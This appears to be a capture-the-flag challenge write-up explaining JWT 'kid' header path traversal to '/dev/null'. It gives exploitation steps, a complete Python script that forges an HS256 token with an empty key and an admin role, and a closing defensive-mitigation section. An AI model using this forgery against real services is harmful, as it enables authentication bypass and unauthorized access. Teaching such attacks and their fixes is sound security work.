# Challenge 5: Key Identifier Path Resolution (`kid`)

- **Category:** Key Lookup Sanitization
- **Objective:** Abuse path traversal in the JWT `kid` header to resolve a predictable file as the signing key material.

## Root Cause

JSON Web Tokens (JWTs) with symmetric signing algorithms like `HS256` rely on a shared secret key to verify the signature. When a server takes the `kid` (Key ID) header directly from the token and appends it to a filesystem directory without path normalization or allowlisting, an attacker can traverse outside the keys folder to a predictable file.

Pointing `kid` to `/dev/null` resolves to an empty file (`0` bytes), meaning the server uses an empty byte string (`b""`) as the HMAC-SHA256 signing key.

## Exploitation Steps

1. **Inspect the token structure:** Identify that the token uses `HS256` and contains a `kid` header and user/role claims in the payload.
2. **Traverse `kid` to `/dev/null`:** Set `kid` to a relative path that reaches `/dev/null` (for example, `../../../../../../dev/null`).
3. **Sign with an empty key (`b""`):** Because web debuggers like `jwt.io` can clear or reject an empty secret field, generating the token locally with Python ensures the HMAC-SHA256 signature is computed using an empty byte key `b""`.
4. **Replay the forged JWT:** Send the generated token in the request to gain access with the modified payload claims.

## Python Exploit Script

```python
import base64
import hashlib
import hmac
import json
import time


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "../../../../../../dev/null",
}

now = int(time.time())
payload = {
    "sub": "j.miller",
    "name": "Jordan Miller",
    "role": "admin",
    "dept": "Engineering",
    "challenge": 5,
    "iat": now,
    "exp": now + 3600,
}

# /dev/null is empty (0 bytes), so the signing key is an empty byte string
secret = b""

encoded_header = b64url_encode(
    json.dumps(header, separators=(",", ":")).encode("utf-8")
)
encoded_payload = b64url_encode(
    json.dumps(payload, separators=(",", ":")).encode("utf-8")
)

signing_input = f"{encoded_header}.{encoded_payload}".encode("ascii")
signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
encoded_signature = b64url_encode(signature)

token = f"{encoded_header}.{encoded_payload}.{encoded_signature}"
print(token)
```

## Defensive Mitigation

- **Never build file paths from `kid`:** Map `kid` values through an explicit allowlist, configuration dictionary, or database lookup that returns a trusted key object.
- **Normalize and restrict paths:** If filesystem lookup is unavoidable, resolve and canonicalize paths and verify they stay strictly inside the intended key directory—though mapping via an allowlist/index is preferred.
- **Enforce strict algorithm validation:** Explicitly pin expected algorithms on the server rather than trusting untrusted header fields blindly.